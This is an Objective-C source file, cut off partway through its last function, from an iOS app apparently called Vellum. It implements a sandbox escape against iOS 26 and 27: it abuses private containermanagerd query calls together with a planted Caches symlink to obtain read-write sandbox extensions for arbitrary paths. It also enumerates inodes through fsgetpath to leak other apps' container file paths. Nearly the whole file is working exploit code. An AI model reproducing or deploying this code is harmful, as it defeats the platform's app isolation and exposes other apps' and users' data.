//
//  MCM27Escape.m
//  Vellum
//
//  实现见 MCM27Escape.h。参考（均为公开研究项目）：
//    forcequitOS/worse_query  (GPL-3.0) — class 7 + part 目录 symlink 原语
//    murk-sus/kamui-escape    (MIT)    — 27.2 实测、flags、动态 app group
//
//  与设备上其它工具共存的约定：所有备份/开关/日志前缀都带 mcm27，
//  绝不复用 KAMUI 的 .bqtool / Library.bq_orig 等名字。
//

#import "MCM27Escape.h"
#import <Foundation/Foundation.h>
#import <objc/message.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include <sys/fsgetpath.h>
#include <sys/mount.h>
#include <fcntl.h>      // fix84: openat / O_NOFOLLOW / O_DIRECTORY
#include <dirent.h>     // fix84: fdopendir / readdir / DT_*
#include <sys/xattr.h>
#include <sys/sysctl.h>
#include <limits.h>
#include <unistd.h>
#include <errno.h>
#include <string.h>
#include <strings.h>    // fix84: strcasecmp
#include <stdlib.h>
#include <stdio.h>

// fix89：大小写不敏感的子串包含判断。
// 不用 strcasestr —— 它是 GNU 扩展，Darwin 上不属于标准头，
// 自己用 strncasecmp 写一遍最稳。
static int mcm27_contains_ci(const char *hay, const char *needle) {
    if (!hay || !needle) return 0;
    const size_t n = strlen(needle);
    if (n == 0) return 1;
    for (const char *h = hay; *h; h++) {
        if (strncasecmp(h, needle, n) == 0) return 1;
    }
    return 0;
}

#define MCM27_LOG(fmt, ...) NSLog(@"[mcm27] " fmt, ##__VA_ARGS__)

// bit32 = 结果带回 path，bit39 = 扩展类型 3（读写），bit35 = 26.x AppGroup 变体
static const uint64_t kFlagPathRW = 0x0000008100000000ULL; // kamui 27.2 主值
static const uint64_t kFlagRW     = 0x0000008000000000ULL; // worse_query
static const uint64_t kFlagAlt26  = 0x0000000800000000ULL; // iOS 26.x AppGroup

static NSString * const kCachesBak  = @"Caches.mcm27_bak";
static NSString * const kLibraryBak = @"Library.mcm27_orig";
// 窗口期内 cfprefsd 之类可能往临时 Library 里补东西，导致 rmdir 失败。
// 那时把这个空壳改名挪开（而不是递归删），保证 rename 一定成功 —— 见 fix54。
static NSString * const kLibraryTmp = @"Library.mcm27_tmp";
static NSString * const kTempMarker = @".mcm27_temp";
static NSString * const kOptInKey   = @"MCM27Class2OptIn";
static NSString * const kGuardKey   = @"MCM27Class2CrashGuard";
static NSString * const kDisabledKey = @"MCM27Class2Disabled";
static NSString * const kInterruptKey = @"MCM27Class2Interrupts";

static char    gStrategy[64] = "none";
static char    gDetail[256] = "";
// ⭐ fix56：本次租约下**应该用哪条路径**去访问目标。
//   containermanagerd 签出来的扩展只覆盖它自己拼出来的那条
//   `<app group>/Library/Caches`，不覆盖 symlink 解析后的真实路径 ——
//   所以拿到 handle 之后必须走这条链接路径，直接写 target 一定被拒。
static char    gLink[PATH_MAX] = "";
static int64_t gLastCode = 0;
static BOOL    gGroupProbed = NO;
static NSString *gGroupID = nil;
static NSString *gGroupRoot = nil;
static BOOL    gRecovered = NO;
static BOOL    gOptInLoaded = NO;
static BOOL    gClass2OptIn = NO;
// 熔断：一个进程最多动两次自身 Library。
// 为什么是 2 而不是 1：本机可能同时存在好几份 PosterBoard 容器（换号后新旧并存），
// 第一次拿到的可能不是系统在服务的那份；只许试一次就等于在赌运气。
static int     gClass2Attempts = 0;
static const int kClass2MaxAttempts = 2;
static void   *gMgr = NULL; // 刻意不 dlclose：containermanagerd 连接状态不能反复卸载
// fix62：设备自适应的 flags 偏好，0 = 原行为（三个 flags 全试）。
static uint64_t gFlagPreference = 0;

// ---------------------------------------------------------------- symbols ---
typedef void    *(*mcm_create_fn)(void);
typedef void     (*mcm_set_class_fn)(void *, uint64_t);
typedef void     (*mcm_set_ids_fn)(void *, xpc_object_t);
typedef void     (*mcm_set_flags_fn)(void *, uint64_t);
typedef void     (*mcm_set_part_fn)(void *, uint64_t);
typedef void     (*mcm_set_domain_fn)(void *, const char *);
typedef void    *(*mcm_get_one_fn)(void *);
typedef void     (*mcm_free_fn)(void *);
typedef char    *(*mcm_copy_token_fn)(void *);
typedef int64_t  (*mcm_consume_fn)(const char *);
typedef int      (*mcm_release_fn)(int64_t);

static mcm_create_fn     p_create;
static mcm_set_class_fn   p_set_class;
static mcm_set_ids_fn     p_set_group;
static mcm_set_ids_fn     p_set_ids;
static mcm_set_flags_fn   p_set_flags;
static mcm_set_part_fn    p_set_part;
static mcm_set_domain_fn  p_set_domain;
static mcm_get_one_fn     p_get_one;
static mcm_free_fn        p_free;
static mcm_copy_token_fn  p_copy_token;
static mcm_consume_fn     p_consume;
static mcm_release_fn     p_release;

static bool MCM27LoadSymbols(void) {
    if (p_create) return true;
    gMgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!gMgr) return false;
    p_create     = (mcm_create_fn)dlsym(gMgr, "container_query_create");
    p_set_class  = (mcm_set_class_fn)dlsym(gMgr, "container_query_set_class");
    p_set_group  = (mcm_set_ids_fn)dlsym(gMgr, "container_query_set_group_identifiers");
    p_set_ids    = (mcm_set_ids_fn)dlsym(gMgr, "container_query_set_identifiers");
    p_set_flags  = (mcm_set_flags_fn)dlsym(gMgr, "container_query_operation_set_flags");
    p_set_part   = (mcm_set_part_fn)dlsym(gMgr, "container_query_operation_set_part");
    p_set_domain = (mcm_set_domain_fn)dlsym(gMgr, "container_query_operation_set_part_domain");
    if (!p_set_domain) {
        p_set_domain = (mcm_set_domain_fn)dlsym(gMgr, "container_query_set_part_domain");
    }
    p_get_one    = (mcm_get_one_fn)dlsym(gMgr, "container_query_get_single_result");
    p_free       = (mcm_free_fn)dlsym(gMgr, "container_query_free");
    p_copy_token = (mcm_copy_token_fn)dlsym(gMgr, "container_copy_sandbox_token");
    p_consume    = (mcm_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    p_release    = (mcm_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    return p_create && p_set_class && p_set_flags && p_set_part && p_get_one &&
           p_free && p_copy_token && p_consume && (p_set_group || p_set_ids);
}

// ------------------------------------------------------------ app group ---
// 运行时读自己的 entitlements，不硬编码 group id；取第一个系统真的给了
// 容器目录的 group（免费签名 / 某些 TrollStore 环境可能一个都没有）。
static void MCM27ProbeGroup(void) {
    if (gGroupProbed) return;
    gGroupProbed = YES;

    void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    typedef CFTypeRef (*sec_create_fn)(CFAllocatorRef);
    typedef CFTypeRef (*sec_copy_fn)(CFTypeRef, CFStringRef, CFErrorRef *);
    sec_create_fn create = (sec_create_fn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
    if (!create && sec) create = (sec_create_fn)dlsym(sec, "SecTaskCreateFromSelf");
    sec_copy_fn copy = (sec_copy_fn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    if (!copy && sec) copy = (sec_copy_fn)dlsym(sec, "SecTaskCopyValueForEntitlement");
    if (!create || !copy) {
        MCM27_LOG(@"SecTask symbols unavailable");
        return;
    }
    CFTypeRef task = create(kCFAllocatorDefault);
    if (!task) return;
    CFTypeRef val = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
    if (val && CFGetTypeID(val) == CFArrayGetTypeID()) {
        CFArrayRef arr = (CFArrayRef)val;
        for (CFIndex i = 0; i < CFArrayGetCount(arr); i++) {
            CFTypeRef item = CFArrayGetValueAtIndex(arr, i);
            if (!item || CFGetTypeID(item) != CFStringGetTypeID()) continue;
            NSString *gid = (__bridge NSString *)item;
            NSURL *u = [[NSFileManager defaultManager]
                        containerURLForSecurityApplicationGroupIdentifier:gid];
            if (u.path.length) {
                gGroupID = [gid copy];
                gGroupRoot = [u.path copy];
                break;
            }
        }
    }
    if (val) CFRelease(val);
    CFRelease(task);
    MCM27_LOG(@"app group id=%@ root=%@", gGroupID ?: @"(none)", gGroupRoot ?: @"(none)");
}

// --------------------------------------------------------------- query ---
// arrayIDs：class 2 的 `container_query_set_identifiers` 要字符串数组，
// 传单个 string 会让 containermanagerd 回错甚至触发客户端断言（bad_query.c 的教训）。
static int64_t MCM27Query(uint64_t cls, NSString *ident, bool groupIDs, bool arrayIDs,
                          uint64_t part, NSString *domain, uint64_t flags) {
    if (!MCM27LoadSymbols()) return -1;
    void *q = p_create();
    if (!q) return -2;

    p_set_class(q, cls);
    xpc_object_t single = xpc_string_create(ident.UTF8String);
    xpc_object_t payload = single;
    if (arrayIDs) {
        xpc_object_t arr = xpc_array_create(&single, 1);
        payload = arr;
    }
    if (groupIDs) {
        if (p_set_group) p_set_group(q, payload);
        else p_set_ids(q, payload);
    } else {
        if (p_set_ids) p_set_ids(q, payload);
        else p_set_group(q, payload);
    }
    if (p_set_part) p_set_part(q, part);
    // 关键：domain 为空时 daemon 不校验 part 目录是不是符号链接。
    if (domain.length && p_set_domain) p_set_domain(q, domain.UTF8String);
    if (p_set_flags) p_set_flags(q, flags);
    // ⚠️ 不要在这里写 xpc_release(payload)：iOS 26 SDK 把 xpc_release 定义成
    //    宏，展开是 `[_o release]`，ObjC ARC 编译单元会直接报
    //    "'release' is unavailable"（bad_query.c 是纯 C 才没踩到）。
    //    single / arr / payload 都是 ARC 管理的局部 xpc_object_t，交给 ARC 即可。
    (void)payload;

    void *res = p_get_one(q);
    int64_t h;
    if (!res) {
        h = -3;
    } else {
        char *tok = p_copy_token(res);
        if (!tok) {
            h = -4;
        } else {
            h = p_consume(tok);
            free(tok);
        }
    }
    p_free(q);
    return h;
}

// -------------------------------------------------------------- restore ---
// 只删我们建的 symlink，再用备份 rename 回去；绝不递归删任何目录，
// 否则会顺着 symlink 把目标容器一起删掉。
static void MCM27RestoreCaches(NSString *caches, NSString *bak) {
    NSFileManager *fm = [NSFileManager defaultManager];
    struct stat st;
    BOOL isLink = (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode));
    if (isLink) {
        unlink(caches.fileSystemRepresentation);
    } else if (lstat(caches.fileSystemRepresentation, &st) == 0) {
        // 真实目录还在（说明没换成功），保持原样，别动它。
        return;
    }
    if ([fm fileExistsAtPath:bak]) {
        [fm moveItemAtPath:bak toPath:caches error:nil];
    } else {
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    }
}

// ---- class-2 的还原（fix54 重写）----------------------------------------------
// 老写法：unlink(symlink) → rmdir(Library) → rename(bak → Library)。
// 只要窗口期内有任何进程往临时 Library 里补了一个文件（cfprefsd 最常见），
// rmdir 就会 ENOTEMPTY，rename 也跟着失败 —— 结果是**真 Library 永远回不来**，
// 用户所有的偏好、缓存全丢在 Library.mcm27_orig 里，而且下次启动的
// MCM27RecoverStale 看到「Library 存在」就什么都不做，直接躺平。
// 新写法保证：只要备份还在，就一定能把备份换回去。
static BOOL MCM27PutBackLibrary(NSString *home) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *lib = [home stringByAppendingPathComponent:@"Library"];
    NSString *bak = [home stringByAppendingPathComponent:kLibraryBak];
    NSString *tmp = [home stringByAppendingPathComponent:kLibraryTmp];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    struct stat st;

    // ① 先拆掉我们建的 symlink。这一步必须在动 Library 之前做完，
    //    否则后面任何递归操作都可能顺着链接删到目标容器。
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }

    // ② 清掉上次留下的空壳（只会是我们自己建的，且里面最多一个 symlink）。
    [fm removeItemAtPath:tmp error:nil];

    // ③ 把「临时 Library」腾走：能 rmdir 最好；不行就改名，绝不递归删除内容。
    if (lstat(lib.fileSystemRepresentation, &st) == 0) {
        if (rmdir(lib.fileSystemRepresentation) != 0) {
            if (![fm moveItemAtPath:lib toPath:tmp error:nil]) {
                MCM27_LOG(@"cannot move temporary Library aside (errno=%d %s)",
                          errno, strerror(errno));
                return NO;
            }
        }
    }

    // ④ 备份换回来。这一步失败 = 数据还在 bak 里，等下次启动再试。
    if (![fm fileExistsAtPath:bak]) {
        [fm removeItemAtPath:tmp error:nil];
        return YES;
    }
    NSError *err = nil;
    if (![fm moveItemAtPath:bak toPath:lib error:&err]) {
        MCM27_LOG(@"restore Library failed: %@", err.localizedDescription);
        // 把空壳放回去，让下一次启动还能再试一次（不然 lib 不存在也不好判断）。
        if ([fm fileExistsAtPath:tmp]) [fm moveItemAtPath:tmp toPath:lib error:nil];
        return NO;
    }
    [fm removeItemAtPath:tmp error:nil];
    return YES;
}

/// iOS 27 起默认用 class-2 回退（27.0.1 / 27.1 / 27.2 一视同仁）。
/// 更早的系统上老通道一般还活着，没必要冒「移动自身 Library」的风险。
static BOOL MCM27Class2AutoOn(void) {
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    if (v.majorVersion > 27) return YES;
    if (v.majorVersion < 27) return NO;
    return YES;
}

static BOOL MCM27Class2Allowed(void) {
    NSUserDefaults *defs = [NSUserDefaults standardUserDefaults];
    if ([defs boolForKey:kDisabledKey]) return NO;
    // 用户在设置里手动关过就以他为准，没动过才按系统版本给默认值。
    if ([defs objectForKey:kOptInKey] != nil) return [defs boolForKey:kOptInKey];
    return MCM27Class2AutoOn();
}

void MCM27RecoverStale(void) {
    if (gRecovered) return;
    gRecovered = YES;
    MCM27ProbeGroup();

    NSFileManager *fm = [NSFileManager defaultManager];
    if (gGroupRoot.length) {
        NSString *lib = [gGroupRoot stringByAppendingPathComponent:@"Library"];
        MCM27RestoreCaches([lib stringByAppendingPathComponent:@"Caches"],
                           [lib stringByAppendingPathComponent:kCachesBak]);
    }

    // ---- class-2 残留 ----
    // 只要备份目录还在，就说明上一次的窗口没走完（App 被系统杀掉 / 崩溃 /
    // 还原失败）。这里**无条件**把它换回去，不再像老版本那样「看着正常就不动」。
    NSString *home = NSHomeDirectory();
    NSString *bak = [home stringByAppendingPathComponent:kLibraryBak];
    NSUserDefaults *defs = [NSUserDefaults standardUserDefaults];

    if (![fm fileExistsAtPath:bak]) {
        [defs setBool:NO forKey:kGuardKey];
        return;
    }

    if (MCM27PutBackLibrary(home)) {
        MCM27_LOG(@"recovered %@ -> Library", kLibraryBak);
    } else {
        MCM27_LOG(@"recover failed; %@ kept for the next launch", kLibraryBak);
    }
    [defs setBool:NO forKey:kGuardKey];

    // 连续两次被中断就认定这条路在这台机器上不稳定，自动永久关掉
    // （设置页有「重新启用」，不会把人锁死）。
    NSInteger interrupts = [defs integerForKey:kInterruptKey] + 1;
    [defs setInteger:interrupts forKey:kInterruptKey];
    if (interrupts >= 2) {
        [defs setBool:YES forKey:kDisabledKey];
        [defs setInteger:0 forKey:kInterruptKey];
        MCM27_LOG(@"class2 disabled after %ld unfinished attempts", (long)interrupts);
    }
    [defs synchronize];
}

// ------------------------------------------------------- strategy 2 (27.2) ---
// ⭐ fix56 关键修正：成功后**保留** symlink，并把 `gLink` 设成这条链接路径。
//   旧版成功后立刻还原 symlink，然后拿原始 target 路径去 probe —— 那必然失败
//   （日志里 `code=26` 就是这个：handle 拿到了，`isReadableFile(target)` 还是 false）。
//   kamui 的 `BQEscape/BQEndEscape` 就是这么设计的，这里照搬。
static int64_t MCM27EscapeClass7(NSString *target) {
    MCM27ProbeGroup();
    if (!gGroupID.length || !gGroupRoot.length) return -6;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *lib = [gGroupRoot stringByAppendingPathComponent:@"Library"];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    NSString *bak = [lib stringByAppendingPathComponent:kCachesBak];
    struct stat st;

    // ① 已经是同一条租约（symlink 还指着同一个 target）→ 直接复用。
    //    一轮导入里 grantAccess 会被叫十几次，每次重建纯属浪费，
    //    而且会把上一次 handle 对应的那条路径当场作废。
    BOOL reused = NO;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        char cur[PATH_MAX];
        ssize_t n = readlink(caches.fileSystemRepresentation, cur, sizeof(cur) - 1);
        if (n > 0) {
            cur[n] = '\0';
            if (strcmp(cur, target.fileSystemRepresentation) == 0) reused = YES;
        }
        if (!reused) {
            unlink(caches.fileSystemRepresentation);
        }
    }

    if (!reused) {
        [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:nil];
        if ([fm fileExistsAtPath:bak]) [fm removeItemAtPath:bak error:nil];
        if (lstat(caches.fileSystemRepresentation, &st) == 0) {
            if (![fm moveItemAtPath:caches toPath:bak error:nil]) return -2;
        }
        if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
            MCM27_LOG(@"symlink failed errno=%d (%s)", errno, strerror(errno));
            MCM27RestoreCaches(caches, bak);
            return -4;
        }
    }

    // fix62：设备/路径推荐的 flags 排第一，其余保持原顺序去重。
    // gFlagPreference == 0 时下面这段与原实现完全等价。
    const uint64_t baseFlags[] = { kFlagPathRW, kFlagRW, kFlagAlt26 };
    uint64_t flags[4] = { 0, 0, 0, 0 };
    size_t flagCount = 0;
    if (gFlagPreference != 0) flags[flagCount++] = gFlagPreference;
    for (size_t i = 0; i < 3 && flagCount < 4; i++) {
        if (baseFlags[i] == gFlagPreference) continue;
        flags[flagCount++] = baseFlags[i];
    }
    int64_t h = -5;
    for (size_t i = 0; i < flagCount; i++) {
        h = MCM27Query(7, gGroupID, true, false, 3, @"", flags[i]);
        MCM27_LOG(@"class7 flags[%zu]=%llx -> %lld", i,
                  (unsigned long long)flags[i], (long long)h);
        if (h >= 0) {
            snprintf(gStrategy, sizeof(gStrategy), "class7-symlink/f%zu", i);
            break;
        }
    }

    if (h >= 0) {
        // ★ 不还原 symlink —— 这是租约。调用方要用 gLink 访问，用完再 MCM27EndEscape。
        snprintf(gLink, sizeof(gLink), "%s", caches.fileSystemRepresentation);
        return h;
    }

    // 失败才还原，别把 app group 容器留在不一致状态。
    MCM27RestoreCaches(caches, bak);
    return h;
}

// ------------------------------------------- strategy 3 (class-2 回退) ---
// 没有 app group（或 app group 那条路被拒）时，改用自己的 app-data 容器：
// 把 `~/Library` 整个挪走 → 建一个空 `~/Library` → 里面放一条指向目标的
// `Caches` symlink → 用 class 2 + part 3 + 空 domain 查询，让内核解析到真实目标。
//
// 这条路的代价是会短暂动到自己的 Library，所以带三重保险：
//   ① 熔断：一个进程最多动两次（盘上可能有好几份容器，只试一次等于赌运气）；
//   ② 崩溃守卫：进来先落一个「进行中」标记，正常还原后才清掉；
//   ③ 中断计数：连续两次没走完就永久关掉（设置页可以重新启用）。
static int64_t MCM27EscapeClass2(NSString *target) {
    if (gClass2Attempts >= kClass2MaxAttempts) {
        snprintf(gDetail, sizeof(gDetail), "这个进程已经试过 %d 次了", gClass2Attempts);
        return -7;
    }
    if (!MCM27Class2Allowed()) {
        snprintf(gDetail, sizeof(gDetail), "class-2 回退没打开（设置 › 壁纸通道里可以打开）");
        return -7;
    }
    NSUserDefaults *defs = [NSUserDefaults standardUserDefaults];
    if ([defs boolForKey:kGuardKey]) {
        // 上次进来后没走到还原就被系统杀了。先清守卫，这一次不硬闯。
        [defs setBool:NO forKey:kGuardKey];
        [defs synchronize];
        snprintf(gDetail, sizeof(gDetail), "上次中断过，这一次先跳过");
        return -7;
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *home = NSHomeDirectory();
    NSString *lib = [home stringByAppendingPathComponent:@"Library"];
    NSString *bak = [home stringByAppendingPathComponent:kLibraryBak];
    NSString *tmp = [home stringByAppendingPathComponent:kLibraryTmp];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier] ?: @"com.vellum.studio";

    // 有残局先收拾（上次还原失败的备份 / 空壳）。
    if ([fm fileExistsAtPath:bak] || [fm fileExistsAtPath:tmp]) {
        MCM27PutBackLibrary(home);
    }
    if ([fm fileExistsAtPath:bak]) {
        snprintf(gDetail, sizeof(gDetail), "上一次的 Library 还没还原回去，先不动它");
        return -2;
    }

    [defs setBool:YES forKey:kGuardKey];
    [defs synchronize];
    gClass2Attempts += 1;

    if (![fm moveItemAtPath:lib toPath:bak error:nil]) {
        [defs setBool:NO forKey:kGuardKey];
        [defs synchronize];
        snprintf(gDetail, sizeof(gDetail), "自己的 Library 挪不动");
        return -2;
    }
    if (![fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:nil]) {
        [fm moveItemAtPath:bak toPath:lib error:nil];
        [defs setBool:NO forKey:kGuardKey];
        [defs synchronize];
        snprintf(gDetail, sizeof(gDetail), "临时 Library 建不出来");
        return -2;
    }
    // 留个标记：以后看到它就知道这个 Library 是我们临时造的，可以放心换走。
    [[NSData data] writeToFile:[lib stringByAppendingPathComponent:kTempMarker] atomically:NO];

    if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        int savedErrno = errno;
        MCM27PutBackLibrary(home);
        [defs setBool:NO forKey:kGuardKey];
        [defs synchronize];
        snprintf(gDetail, sizeof(gDetail), "建符号链接失败（errno %d）", savedErrno);
        return -4;
    }

    const uint64_t flags[] = { kFlagPathRW, kFlagRW };
    int64_t h = -5;
    for (size_t i = 0; i < sizeof(flags) / sizeof(flags[0]); i++) {
        h = MCM27Query(2, bid, false, true, 3, @"", flags[i]);
        MCM27_LOG(@"class2 flags[%zu]=%llx -> %lld", i,
                  (unsigned long long)flags[i], (long long)h);
        if (h >= 0) {
            snprintf(gStrategy, sizeof(gStrategy), "class2-parent/f%zu", i);
            break;
        }
    }

    // 顺序不能反：MCM27PutBackLibrary 内部先 unlink symlink 再换目录，
    // 保证任何情况下都不会顺着链接动到目标容器。
    BOOL restored = MCM27PutBackLibrary(home);
    [defs setBool:NO forKey:kGuardKey];
    if (restored) [defs setInteger:0 forKey:kInterruptKey];
    [defs synchronize];

    if (h >= 0) {
        // class-2 这条把自身 Library 换回去了，扩展覆盖的就是 target 本身
        // （kamui 的 class2-parent 也是 `*linkOut = target`），所以直接用原路径。
        snprintf(gLink, sizeof(gLink), "%s", target.fileSystemRepresentation);
        if (!restored) {
            snprintf(gDetail, sizeof(gDetail), "扩展拿到了，但 Library 没换回去（重启 App 会自动恢复）");
        }
        return h;
    }
    if (!restored) {
        snprintf(gDetail, sizeof(gDetail), "扩展没拿到，而且 Library 没换回去（重启 App 会自动恢复）");
        return -8;
    }
    snprintf(gDetail, sizeof(gDetail), "容器查询被拒绝或内核拒发扩展（%lld）", (long long)h);
    return h;
}

// --------------------------------------------------------------- public ---
int64_t MCM27Escape(const char *target) {
    if (!target || target[0] != '/') { gLastCode = -255; return -255; }
    MCM27RecoverStale();
    if (!gOptInLoaded) {
        gClass2OptIn = MCM27Class2Allowed();
        gOptInLoaded = YES;
    }
    snprintf(gStrategy, sizeof(gStrategy), "none");
    gDetail[0] = '\0';
    gLink[0] = '\0';
    NSString *path = [NSString stringWithUTF8String:target];
    if (!path.length) { gLastCode = -255; return -255; }

    MCM27_LOG(@"escape start target=%s group=%s optin=%d", target,
              gGroupID ? gGroupID.UTF8String : "(none)", gClass2OptIn ? 1 : 0);

    int64_t h = MCM27EscapeClass7(path);
    gLastCode = h;
    if (h >= 0) return h;

    // 主力路径拿不到（无 group / 准备失败 / daemon 拒查）时走 class-2 回退。
    // ★ fix54：27 起这条回退**默认就试**，不再等用户手动开 —— 27.2 上
    //   app group 那条路经常拿不到容器，不试这条就等于没有直写通道。
    int64_t h2 = MCM27EscapeClass2(path);
    if (h2 >= 0) { gLastCode = h2; return h2; }
    // 真尝试过且失败就记下最后一个错误码；是否还能再试由 gClass2Attempts 管。
    gLastCode = h2;
    return gLastCode;
}

void MCM27Release(int64_t handle) {
    if (handle < 0) return;
    if (!p_release) {
        p_release = (mcm_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    }
    if (p_release) p_release(handle);
}

const char *MCM27LastLink(void) { return gLink; }

// 结束租约：释放扩展 + 还原 app group 的 Library/Caches。
// 顺序不能反：先 release 再还原没有依赖，但还原必须在 unlink symlink 之后
// （MCM27RestoreCaches 内部先 unlink 再把备份 rename 回来）。
void MCM27EndEscape(int64_t handle) {
    MCM27Release(handle);
    if (!gLink[0]) return;
    MCM27ProbeGroup();
    if (gGroupRoot.length) {
        NSString *lib = [gGroupRoot stringByAppendingPathComponent:@"Library"];
        MCM27RestoreCaches([lib stringByAppendingPathComponent:@"Caches"],
                           [lib stringByAppendingPathComponent:kCachesBak]);
    }
    gLink[0] = '\0';
}

// ------------------------------------------------------------- pathleak ---
// 沙盒不让我们 readdir 别人的容器目录（`Data/Application` 直接 EPERM），
// 但 `fsgetpath` 只按 inode 反查路径，不需要读权限。这就是 kamui 的 bq_list /
// worse_query 的 pathleak：暴力枚举 inode，只留下「指定目录的直接子项」。
int MCM27ListChildren(const char *dir, uint64_t maxInode, char **out) {
    if (out) *out = NULL;
    if (!dir || dir[0] != '/') return -255;
    if (maxInode < 1) maxInode = 400000;

    struct statfs sfs;
    if (statfs(dir, &sfs) != 0) return -1;
    fsid_t fsid = sfs.f_fsid;

    // 前缀归一化：`/private/var/...` 与 `/var/...` 是同一个地方，
    // 而 fsgetpath 返回的是 `/private/var/...`，两边必须统一，否则一条都匹配不上。
    char prefix[PATH_MAX];
    snprintf(prefix, sizeof(prefix), "%s", dir);
    size_t plen = strlen(prefix);
    while (plen > 1 && prefix[plen - 1] == '/') prefix[--plen] = '\0';
    const char *cmp = prefix;
    if (strncmp(cmp, "/private/var/", 13) == 0) {
        cmp += 8;   // 去掉 "/private"
        plen -= 8;
    }

    size_t cap = 1 << 16, len = 0;
    char *buf = malloc(cap);
    if (!buf) return -2;
    buf[0] = '\0';

    char path[PATH_MAX];
    for (uint64_t ino = 1; ino <= maxInode; ino++) {
        ssize_t n = fsgetpath(path, sizeof(path), &fsid, ino);
        if (n <= 0) continue;
        const char *p = path;
        if (strncmp(p, "/private/var/", 13) == 0) p += 8;
        if (strncmp(p, cmp, plen) != 0) continue;
        if (p[plen] != '/') continue;
        if (strchr(p + plen + 1, '/')) continue;   // 只要直接子项
        size_t need = strlen(p) + 2;
        if (len + need > cap) {
            size_t next = cap * 2;
            char *t = realloc(buf, next);
            if (!t) break;
            buf = t;
            cap = next;
        }
        len += snprintf(buf + len, cap - len, "%s\n", p);
    }
    if (out) *out = buf; else free(buf);
    return 0;
}

// ------------------------------------------- fix84 · 全卷 fsgetpath 扫描 ---
// 与 MCM27ListChildren 的区别：不再 `strchr(p+plen+1,'/')` 跳过深层路径，
// 而是保留任意深度的子路径。这样一次扫描就能拿到
//   B42140A3-.../Library/Caches/MappedImageCache/xxx/Foo-Dark.cpbitmap
// 这类藏在容器内部的壁纸缓存文件，且全程不需要 readdir 权限。
int MCM27ScanPathsByInode(const char *rootPrefix, const char *suffix,
                          uint64_t maxInode, uint32_t maxResults,
                          char **out, int *outErrno,
                          uint64_t *outScanned, uint64_t *outHits) {
    if (out) *out = NULL;
    if (outErrno) *outErrno = 0;
    if (outScanned) *outScanned = 0;
    if (outHits) *outHits = 0;
    if (!out) return -255;
    if (maxInode < 1) maxInode = 400000;
    if (maxResults < 1) maxResults = 2048;

    // 取卷 fsid：优先用调用方给的容器根，退到本 App 沙盒（同一卷）。
    struct statfs sfs;
    const char *probe = (rootPrefix && rootPrefix[0] == '/')
        ? rootPrefix : "/private/var/mobile";
    if (suffix && suffix[0] == '\0') suffix = NULL;
    if (statfs(probe, &sfs) != 0) {
        if (outErrno) *outErrno = errno;
        NSString *docs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        const char *fallback = docs.fileSystemRepresentation ?: "/private/var";
        if (statfs(fallback, &sfs) != 0) {
            if (outErrno) *outErrno = errno;
            return -1;
        }
    }
    fsid_t fsid = sfs.f_fsid;

    // 前缀归一化：/private/var/... 与 /var/... 是同一个地方
    char prefix[PATH_MAX]; prefix[0] = '\0';
    size_t plen = 0;
    if (rootPrefix && rootPrefix[0] == '/') {
        snprintf(prefix, sizeof(prefix), "%s", rootPrefix);
        plen = strlen(prefix);
        while (plen > 1 && prefix[plen - 1] == '/') prefix[--plen] = '\0';
        if (strncmp(prefix, "/private/var/", 13) == 0) {
            memmove(prefix, prefix + 8, plen - 8 + 1);
            plen -= 8;
        }
    }
    const size_t slen = suffix ? strlen(suffix) : 0;
    // fix89：suffix 以 '~' 开头 = 按**子串**匹配（大小写不敏感）。
    // 用途：找 ".../MappedImageCache/com.apple.CarPlayApp.wallpaper-images/..." 这种
    // 目录名固定、文件名完全未知的位置。按后缀永远匹配不到（壁纸文件名可能是
    // CarCanvas-<时间戳>-Dark.cpbitmap，也可能是别的扩展名）。
    const char *needle = (suffix && suffix[0] == '~') ? suffix + 1 : NULL;

    size_t cap = 1 << 16, len = 0;
    char *buf = malloc(cap);
    if (!buf) { if (outErrno) *outErrno = ENOMEM; return -2; }
    buf[0] = '\0';

    char path[PATH_MAX];
    uint64_t hits = 0;
    for (uint64_t ino = 1; ino <= maxInode; ino++) {
        ssize_t n = fsgetpath(path, sizeof(path), &fsid, ino);
        if (n <= 0) continue;
        const char *p = path;
        if (strncmp(p, "/private/var/", 13) == 0) p += 8;
        if (plen > 0) {
            if (strncmp(p, prefix, plen) != 0) continue;
            if (p[plen] != '/') continue;
        }
        const size_t l = strlen(p);
        if (needle) {
            if (!mcm27_contains_ci(p, needle)) continue;
        } else if (slen > 0) {
            if (l < slen) continue;
            if (strcasecmp(p + l - slen, suffix) != 0) continue;
        }
        const size_t need = l + 2;
        if (len + need > cap) {
            const size_t next = cap * 2;
            char *t = realloc(buf, next);
            if (!t) break;
            buf = t; cap = next;
        }
        len += snprintf(buf + len, cap - len, "%s\n", p);
        hits++;
